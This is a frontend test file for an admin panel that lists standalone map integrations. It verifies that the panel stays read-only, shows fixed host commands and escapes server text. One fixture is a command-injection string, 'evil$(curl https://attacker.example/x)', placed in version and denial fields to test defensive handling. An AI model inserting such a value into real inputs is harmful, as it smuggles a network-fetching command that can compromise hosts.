import { QueryClientProvider } from "@tanstack/react-query";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
import { AdminJobEffectsProvider } from "@/lib/admin/adminJobEffects";
import { cleanup, createTestQueryClient, fireEvent, render, screen, waitFor } from "@/test";
import { STANDALONE_HOST_COMMANDS } from "./ExtensionHostCommands";
import { StandaloneIntegrationsPanel } from "./StandaloneIntegrationsPanel";

vi.mock("next-intl", async () => (await import("@/test/intl")).mockNextIntlWithCatalog());

vi.mock("@/integration-api/runtime/EnvProvider", () => ({
  useEnv: () => ({ apiUrl: "https://admin.example" }),
}));
const requests: Array<{ url: URL; init: RequestInit | undefined }> = [],
  queries: ReturnType<typeof createTestQueryClient>[] = [];
// Server strings shaped like commands, URLs and markup: none may reach a host command.
const hostile = "evil$(curl https://attacker.example/x)";
const standalone = {
  integrationId: "legacy-map",
  version: "1.0",
  ownership: "standalone",
  extensionId: null,
  contentDigest: "a".repeat(64),
  provenance: "artifact",
  removable: true,
  denialReason: null,
};
const entries = [
  standalone,
  {
    ...standalone,
    integrationId: "hand-copied",
    version: null,
    ownership: "unmanaged",
    contentDigest: null,
    provenance: null,
    removable: false,
  },
  {
    ...standalone,
    integrationId: "catalog-map",
    ownership: "extension",
    extensionId: "catalog-ext",
    provenance: null,
    removable: false,
    denialReason: "Managed by a catalog extension",
  },
  {
    ...standalone,
    integrationId: "clash",
    version: hostile,
    ownership: "conflict",
    provenance: null,
    removable: false,
    denialReason: `<b>${hostile}</b>`,
    pendingTransactionId: "07439c52-4ebd-4d77-a5c2-4a15a7eb2661",
  },
];
beforeEach(() => {
  requests.length = 0;
  vi.stubGlobal("fetch", async (raw: string, init?: RequestInit) => {
    const url = new URL(raw);
    requests.push({ url, init });
    if (url.pathname.endsWith("/standalone-integrations")) return Response.json({ entries });
    throw Error(`Unexpected ${url.pathname}`);
  });
});
afterEach(() => {
  cleanup();
  for (const query of queries.splice(0)) query.clear();
  vi.unstubAllGlobals();
});
function mount() {
  const query = createTestQueryClient();
  queries.push(query);
  render(
    <QueryClientProvider client={query}>
      <AdminJobEffectsProvider>
        <StandaloneIntegrationsPanel />
      </AdminJobEffectsProvider>
    </QueryClientProvider>,
  );
}
const writes = () =>
  requests.filter((x) => (x.init?.method ?? "GET").toUpperCase() !== "GET").length;

it("lists every recorded integration read-only, whatever owns it", async () => {
  mount();
  await screen.findByText("legacy-map");
  for (const id of ["hand-copied", "catalog-map", "clash"])
    expect(screen.getByText(id)).toBeInTheDocument();
  expect(screen.getByText(/Ownership: standalone/)).toBeInTheDocument();
  expect(screen.getByText(/Version: unknown · Ownership: unmanaged/)).toBeInTheDocument();
  expect(screen.getByText(/Ownership: extension/)).toBeInTheDocument();
  expect(screen.getByText(/Ownership: conflict/)).toBeInTheDocument();
  expect(screen.getByText("Part of the extension catalog-ext.")).toBeInTheDocument();
  expect(screen.getByText("Source: artifact")).toBeInTheDocument();
  expect(screen.getAllByText("Source: not recorded")).toHaveLength(3);
  expect(screen.getByRole("link", { name: "Inspect original Activity" })).toHaveAttribute(
    "href",
    "/admin/activity",
  );
  expect(screen.queryByRole("button", { name: /^(Remove|Install|Review|Adopt)/ })).toBeNull();
  expect(screen.queryByText(/review a new source/i)).toBeNull();
  expect(document.querySelector("input")).toBeNull();
});

it("sends no write from a signed-in admin, including after a refresh", async () => {
  mount();
  await screen.findByText("legacy-map");
  fireEvent.click(screen.getByRole("button", { name: "Refresh local inventory" }));
  await waitFor(() =>
    expect(
      requests.filter((x) => x.url.pathname.endsWith("/standalone-integrations")),
    ).toHaveLength(2),
  );
  for (const request of requests)
    expect(request.url.pathname).toMatch(/\/standalone-integrations$/);
  expect(writes()).toBe(0);
});

it("shows only the fixed host commands, the API restart and the guide", async () => {
  mount();
  await screen.findByText("legacy-map");
  const commands = [...document.querySelectorAll("pre")].map((x) => x.textContent);
  expect(commands).toEqual([
    "openmapx integrations install <artifact> --artifact --sha256 <sha256>",
    "openmapx integrations remove <id>",
    "openmapx services restart api",
  ]);
  expect(commands).toEqual(Object.values(STANDALONE_HOST_COMMANDS));
  for (const command of commands)
    for (const untrusted of [
      "legacy-map",
      "hand-copied",
      "catalog-ext",
      "aaaa",
      hostile,
      "https://",
    ])
      expect(command).not.toContain(untrusted);
  expect(
    screen.getByRole("link", { name: "How to manage standalone integrations" }),
  ).toHaveAttribute(
    "href",
    "https://docs.openmapx.org/administration/community-extensions/#standalone-integrations",
  );
  expect(screen.getByText(/OpenMapX API loads it into its own process/)).toBeInTheDocument();
  expect(screen.getByText(/web app and the mobile app's web view load it/)).toBeInTheDocument();
});

it("renders untrusted server text as text, never as markup", async () => {
  mount();
  await screen.findByText("clash");
  expect(screen.getByText(`<b>${hostile}</b>`)).toBeInTheDocument();
  expect(document.querySelector("b")).toBeNull();
});

it("explains an unavailable inventory without pointing at retired work", async () => {
  vi.stubGlobal("fetch", async () => Response.json({ error: "down" }, { status: 503 }));
  mount();
  expect(
    await screen.findByText("The local inventory is unavailable. Refresh to try again."),
  ).toBeInTheDocument();
});
